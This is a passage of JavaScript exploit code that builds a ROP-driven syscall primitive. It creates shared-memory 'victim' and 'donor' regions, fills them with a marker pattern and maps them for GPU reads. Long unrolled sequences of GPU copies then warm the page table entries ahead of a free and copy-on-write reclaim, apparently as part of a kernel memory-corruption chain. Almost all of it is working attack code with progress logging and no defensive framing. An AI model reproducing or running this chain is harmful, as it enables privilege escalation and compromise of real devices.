    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12v-shm-open');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12vFdL = stage_view.getUint32(RESULT_OFF, true);
    const p12vFdH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12v-shm-open', `res=0x${hex32(p12vFdH)}${hex32(p12vFdL)}`);
    if (p12vFdH !== 0 || p12vFdL >= 0x80000000) {
      verdict('P12V_SHM_OPEN_FAIL|res=0x' + hex32(p12vFdH) + hex32(p12vFdL), 'fail');
      return;
    }
    const p12v_fd = p12vFdL;

    // Two 128-page donors (2 MiB each), scanned with proven single-page GPU
    // copies. 256 pages total raises the reclaim chance vs 128 without the
    // chained-PM4/scan-shm memory hit.
    const P12FD_PAGES = 128;
    const P12FD_TOTAL_PAGES = P12FD_PAGES * 2;
    const P12FD_VICTIM_SIZE = P12FD_PAGES * 0x4000;
    const P12FD_CHAIN = p12_map_off + 0x4000;
    if (P12FD_CHAIN + 0x4f00 > 0x20000) { verdict('P12FD_CHAIN_SPACE_FAIL', 'fail'); return; }
    // PAT source page + iovec array for one writev(fd, iov, 128) that fills
    // the whole donor with PAT, forcing every shm page to exist before free.
    const p12fdPatIovOff = 0x10000;
    const p12fdPatBufVa = stage.backing + p12_map_off;
    for (let i = 0; i < 0x4000; i += 8) stage_write64(stage_view, p12_map_off + i, 0x4141414141414141n);
    for (let i = 0; i < P12FD_PAGES; i++) {
      stage_write64(stage_view, p12fdPatIovOff + i * 16, p12fdPatBufVa);
      stage_write64(stage_view, p12fdPatIovOff + i * 16 + 8, 0x4000);
    }

    // ftruncate victim P (first donor)
    p12_frame(480, p12v_fd, P12FD_VICTIM_SIZE, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12v-ftruncate');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12vFtL = stage_view.getUint32(RESULT_OFF, true);
    const p12vFtH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12v-ftruncate', `res=0x${hex32(p12vFtH)}${hex32(p12vFtL)}|fd=0x${hex32(p12v_fd)}`);
    if (p12vFtL !== 0 || p12vFtH !== 0) {
      verdict('P12V_FTRUNCATE_FAIL|res=0x' + hex32(p12vFtH) + hex32(p12vFtL), 'fail');
      return;
    }

    // Populate every donor1 shm page with PAT via one writev syscall.
    p12_frame(121, p12v_fd, stage.backing + p12fdPatIovOff, P12FD_PAGES, 0, 0, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12vFillL = stage_view.getUint32(RESULT_OFF, true), p12vFillH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12v-patfill', `res=0x${hex32(p12vFillH)}${hex32(p12vFillL)}`);
    if (p12vFillL !== P12FD_VICTIM_SIZE || p12vFillH !== 0) { verdict('P12V_PWRITE_FAIL|res=0x' + hex32(p12vFillH) + hex32(p12vFillL), 'fail'); return; }

    // victim P: MAP_PRIVATE, PROT_READ|PROT_GPU_READ
    p12_frame(477, 0, P12FD_VICTIM_SIZE, 0x11, 0x2, p12v_fd, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12v-mmap');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12vMmL = stage_view.getUint32(RESULT_OFF, true);
    const p12vMmH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12v-mmap', `res=0x${hex32(p12vMmH)}${hex32(p12vMmL)}|fd=0x${hex32(p12v_fd)}`);
    if (p12vMmH === 0xffffffff && p12vMmL === 0xffffffff) {
      verdict('P12V_MMAP_FAIL', 'fail');
      return;
    }
    const p12v_va = p12vMmL + p12vMmH * 4294967296;

    // Second donor (P2), same size. Uses unique names because later dead
    // probe paths in this function already declare p12v2_*.
    p12_frame(482, 1, 0x202, 0x1ff);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12vB-shm-open');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12vBFdL = stage_view.getUint32(RESULT_OFF, true);
    const p12vBFdH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12vB-shm-open', `res=0x${hex32(p12vBFdH)}${hex32(p12vBFdL)}`);
    if (p12vBFdH !== 0 || p12vBFdL >= 0x80000000) {
      verdict('P12VB_SHM_OPEN_FAIL|res=0x' + hex32(p12vBFdH) + hex32(p12vBFdL), 'fail');
      return;
    }
    const p12fdV2_fd = p12vBFdL;

    p12_frame(480, p12fdV2_fd, P12FD_VICTIM_SIZE, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12vB-ftruncate');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12vBFtL = stage_view.getUint32(RESULT_OFF, true);
    const p12vBFtH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12vB-ftruncate', `res=0x${hex32(p12vBFtH)}${hex32(p12vBFtL)}|fd=0x${hex32(p12fdV2_fd)}`);
    if (p12vBFtL !== 0 || p12vBFtH !== 0) {
      verdict('P12VB_FTRUNCATE_FAIL|res=0x' + hex32(p12vBFtH) + hex32(p12vBFtL), 'fail');
      return;
    }
    // Populate every donor2 shm page with PAT via one writev syscall.
    p12_frame(121, p12fdV2_fd, stage.backing + p12fdPatIovOff, P12FD_PAGES, 0, 0, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12vBFillL = stage_view.getUint32(RESULT_OFF, true), p12vBFillH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12vB-patfill', `res=0x${hex32(p12vBFillH)}${hex32(p12vBFillL)}`);
    if (p12vBFillL !== P12FD_VICTIM_SIZE || p12vBFillH !== 0) { verdict('P12VB_PWRITE_FAIL|res=0x' + hex32(p12vBFillH) + hex32(p12vBFillL), 'fail'); return; }

    p12_frame(477, 0, P12FD_VICTIM_SIZE, 0x11, 0x2, p12fdV2_fd, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12vB-mmap');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12vBMmL = stage_view.getUint32(RESULT_OFF, true);
    const p12vBMmH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12vB-mmap', `res=0x${hex32(p12vBMmH)}${hex32(p12vBMmL)}|fd=0x${hex32(p12fdV2_fd)}`);
    if (p12vBMmH === 0xffffffff && p12vBMmL === 0xffffffff) {
      verdict('P12VB_MMAP_FAIL', 'fail');
      return;
    }
    const p12fdV2_va = p12vBMmL + p12vBMmH * 4294967296;

    const p12fdPageVa = (i) => (i < P12FD_PAGES ? p12v_va + i * 0x4000 : p12fdV2_va + (i - P12FD_PAGES) * 0x4000);

    // Warm every donor page through its own GPU PTE before free/COW.
    p12WaitNs = 50000000;
    p12_setup_gpu_copy(p12v_va + 0x0, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0xc000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x10000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x14000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x18000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x1c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x20000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x24000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x28000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x2c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x30000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x34000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x38000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x3c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x40000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x44000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x48000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x4c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x50000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x54000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x58000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x5c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x60000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x64000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x68000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x6c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x70000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x74000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x78000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x7c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x80000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x84000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x88000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x8c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x90000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x94000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x98000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x9c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0xa0000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0xa4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0xa8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0xac000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0xb0000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0xb4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0xb8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0xbc000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0xc0000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0xc4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0xc8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0xcc000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0xd0000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0xd4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0xd8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0xdc000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0xe0000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0xe4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0xe8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0xec000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0xf0000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0xf4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0xf8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0xfc000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x100000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x104000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x108000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x10c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x110000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x114000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x118000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x11c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x120000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x124000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x128000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x12c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x130000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x134000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x138000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x13c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x140000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x144000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x148000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x14c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x150000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x154000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x158000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x15c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x160000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x164000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x168000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x16c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x170000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x174000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x178000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x17c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x180000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x184000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x188000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x18c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x190000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
